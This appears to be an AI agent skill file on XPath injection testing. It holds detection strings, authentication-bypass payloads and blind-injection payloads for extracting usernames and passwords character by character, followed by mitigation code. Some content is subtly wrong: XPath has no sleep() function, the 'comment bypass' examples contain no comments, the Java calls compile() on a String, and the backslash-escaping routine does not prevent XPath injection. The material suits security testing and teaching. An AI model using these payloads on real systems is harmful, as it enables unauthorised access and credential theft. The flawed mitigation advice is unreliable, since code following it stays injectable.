---
name: xpath-injection-testing
description: Professional skills and methodology for testing XPath injection vulnerabilities
version: 1.0.0
---

# XPath Injection Vulnerability Testing

## Overview

XPath injection is a vulnerability similar to SQL injection, exploiting flaws in the construction of XPath query statements that can lead to information disclosure, authentication bypass, and other issues. This skill provides methods for detecting, exploiting, and mitigating XPath injection vulnerabilities.

## Vulnerability Principle

Applications directly concatenate user input into XPath query statements without sufficient validation and filtering, allowing attackers to modify query logic.

**Dangerous Code Example:**
```java
String xpath = "//user[username='" + username + "' and password='" + password + "']";
XPathExpression expr = xpath.compile(xpath);
NodeList nodes = (NodeList) expr.evaluate(doc, XPathConstants.NODESET);
```

## XPath Basics

### Query Syntax

**Basic Queries:**
```
//user[username='admin']
//user[@id='1']
//user[username='admin' and password='pass']
//user[username='admin' or username='user']
```

### Functions

**Common Functions:**
- `text()` - Retrieve text content
- `count()` - Count nodes
- `substring()` - Substring extraction
- `string-length()` - String length
- `contains()` - Contains check

## Testing Methods

### 1. Identify XPath Input Points

**Common Functions:**
- User login
- Data search
- XML data query
- Configuration query

### 2. Basic Detection

**Test Special Characters:**
```
' or '1'='1
' or '1'='1' or '
' or 1=1 or '
') or ('1'='1
```

**Test Logical Operators:**
```
' or '1'='1
' and '1'='2
' or 1=1 or '
```

### 3. Authentication Bypass

**Basic Bypass:**
```
Username: admin' or '1'='1
Password: anything
Query: //user[username='admin' or '1'='1' and password='anything']
```

**More Precise Bypass:**
```
Username: admin') or ('1'='1
Query: //user[username='admin') or ('1'='1' and password='*']
```

### 4. Information Disclosure

**Enumerate Users:**
```
' or 1=1 or '
' or '1'='1
') or 1=1 or ('
```

**Retrieve Node Count:**
```
' or count(//user)>0 or '
```

**Retrieve Specific Nodes:**
```
' or substring(//user[1]/username,1,1)='a' or '
```

## Exploitation Techniques

### Authentication Bypass

**Method 1: Logic Bypass**
```
Input: admin' or '1'='1
Query: //user[username='admin' or '1'='1' and password='*']
Result: Matches all users
```

**Method 2: Comment Bypass**
```
Input: admin')] | //* | //*[('
Query: //user[username='admin')] | //* | //*[('' and password='*']
```

**Method 3: Boolean Blind Injection**
```
' or substring(//user[1]/username,1,1)='a' or '
' or substring(//user[1]/username,1,1)='b' or '
```

### Information Disclosure

**Enumerate All Users:**
```
' or 1=1 or '
Result: Returns all user nodes
```

**Retrieve Username:**
```
' or substring(//user[1]/username,1,1)='a' or '
' or substring(//user[1]/username,2,1)='d' or '
Gradually retrieve each character
```

**Retrieve Password:**
```
' or substring(//user[1]/password,1,1)='p' or '
Gradually retrieve password characters
```

### Blind Injection Techniques

**Time-Based Blind Injection:**
```
' or count(//user[substring(username,1,1)='a'])>0 and sleep(5) or '
```

**Boolean-Based Blind Injection:**
```
' or substring(//user[1]/username,1,1)='a' or '
Observe response differences
```

## Bypass Techniques

### Encoding Bypass

**URL Encoding:**
```
' or '1'='1 → %27%20or%20%271%27%3D%271
```

**HTML Entity Encoding:**
```
' → &#39;
" → &quot;
< → &lt;
> → &gt;
```

### Comment Bypass

**Using Comments:**
```
' or 1=1 or '
' or '1'='1' or '
```

### Function Bypass

**Using Different Functions:**
```
substring(//user[1]/username,1,1)
substring(//user[position()=1]/username,1,1)
//user[1]/username/text()[1]
```

## Tool Usage

### XPath Expression Testing

**Online Tools:**
- XPath Tester
- XMLSpy
- Oxygen XML Editor

### Burp Suite

1. Intercept XPath query requests
2. Modify query parameters
3. Observe response results

### Python Script

```python
from lxml import etree
from lxml.etree import XPath

# Load XML document
doc = etree.parse('users.xml')

# Test injection
xpath_expr = "//user[username='admin' or '1'='1']"
xpath = XPath(xpath_expr)
results = xpath(doc)
print(results)
```

## Verification and Reporting

### Verification Steps

1. Confirm control over the XPath query
2. Verify authentication bypass or information disclosure
3. Assess impact (unauthorized access, data leakage, etc.)
4. Record complete Proof of Concept (PoC)

### Reporting Key Points

- Vulnerability location and input parameters
- XPath query construction method
- Complete exploitation steps and PoC
- Remediation suggestions (input validation, parameterized queries, etc.)

## Mitigation Measures

### Recommended Solutions

1. **Input Validation**
   ```java
   private static final String[] XPATH_ESCAPE_CHARS = 
       {"'", "\"", "[", "]", "(", ")", "=", ">", "<", " "};
   
   public static String escapeXPath(String input) {
       if (input == null) {
         return null;
       }
       StringBuilder sb = new StringBuilder();
       for (int i = 0; i < input.length(); i++) {
         char c = input.charAt(i);
         if (Arrays.asList(XPATH_ESCAPE_CHARS).contains(String.valueOf(c))) {
           sb.append("\\");
         }
         sb.append(c);
       }
       return sb.toString();
   }
   ```

2. **Parameterized Queries**
   ```java
   // Use XPath variables
   String xpath = "//user[username=$username and password=$password]";
   XPathExpression expr = xpath.compile(xpath);
   XPathVariableResolver resolver = new MapVariableResolver(
       Map.of("username", escapedUsername, "password", escapedPassword));
   expr.setXPathVariableResolver(resolver);
   ```

3. **Whitelist Validation**
   ```java
   // Allow only specific characters
   if (!input.matches("^[a-zA-Z0-9@._-]+$")) {
       throw new IllegalArgumentException("Invalid input");
   }
   ```

4. **Use Precompiled Queries**
   ```java
   // Define query templates in advance
   private static final String LOGIN_QUERY = 
       "//user[username=$1 and password=$2]";
   
   // Use parameter binding
   ```

5. **Principle of Least Privilege**
   - Restrict XPath query scope
   - Implement access controls
   - Limit queryable nodes

## Precautions

- Conduct testing only in authorized environments
- Note syntax differences between XPath versions
- Avoid affecting XML data during testing
- Understand the target application's XPath implementation
